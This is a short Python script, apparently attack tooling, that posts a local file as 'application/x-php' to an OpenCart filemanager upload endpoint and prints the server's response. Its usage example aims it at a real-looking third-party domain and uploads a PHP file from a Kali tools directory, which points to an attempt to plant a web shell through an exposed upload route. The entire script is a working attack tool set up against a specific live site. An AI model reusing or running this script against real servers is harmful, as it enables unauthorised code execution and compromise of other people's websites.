#!/usr/bin/env python3
"""
Upload a file to a specific endpoint using multipart/form-data.
"""

import requests
import sys
import os

def upload_file(target_url, file_path):
    """
    Upload a file to the given URL.
    
    Args:
        target_url (str): The upload endpoint URL.
        file_path (str): Path to the file to upload.
    
    Returns:
        requests.Response object or None if error.
    """
    if not os.path.isfile(file_path):
        print(f"[-] Error: File '{file_path}' not found.")
        return None

    # Prepare the multipart form data
    # The field name might be 'file' or 'image' – common values. 
    # Adjust if you know the exact field name (e.g., 'upload', 'userfile').
    # For OpenCart filemanager, the field name is typically 'file'.
    with open(file_path, 'rb') as f:
        files = {
            'file': (os.path.basename(file_path), f, 'application/x-php')
        }
        # Additional data if needed (e.g., CSRF token) – add here as 'data' param.
        # Example: data = {'token': 'some_csrf_token'}
        try:
            print(f"[*] Uploading '{file_path}' to {target_url}")
            response = requests.post(target_url, files=files, verify=True)  # verify SSL
            return response
        except requests.exceptions.RequestException as e:
            print(f"[-] Request failed: {e}")
            return None

def main():
    if len(sys.argv) != 3:
        print("Usage: python upload_to_endpoint.py <target_url> <file_path>")
        print("Example: python upload_to_endpoint.py https://kcaa.or.ke/index.php?route=common/filemanager/upload /home/kali/tools/wk/vx/drup.php")
        sys.exit(1)

    target_url = sys.argv[1]
    file_path = sys.argv[2]

    response = upload_file(target_url, file_path)
    if response:
        print(f"[+] HTTP Status: {response.status_code}")
        print("[+] Response headers:")
        for key, value in response.headers.items():
            print(f"    {key}: {value}")
        print("[+] Response body (first 500 chars):")
        print(response.text[:500])
        if response.status_code == 200:
            print("[+] Upload may have succeeded (check response details).")
        else:
            print("[-] Upload likely failed.")

if __name__ == "__main__":
    main()
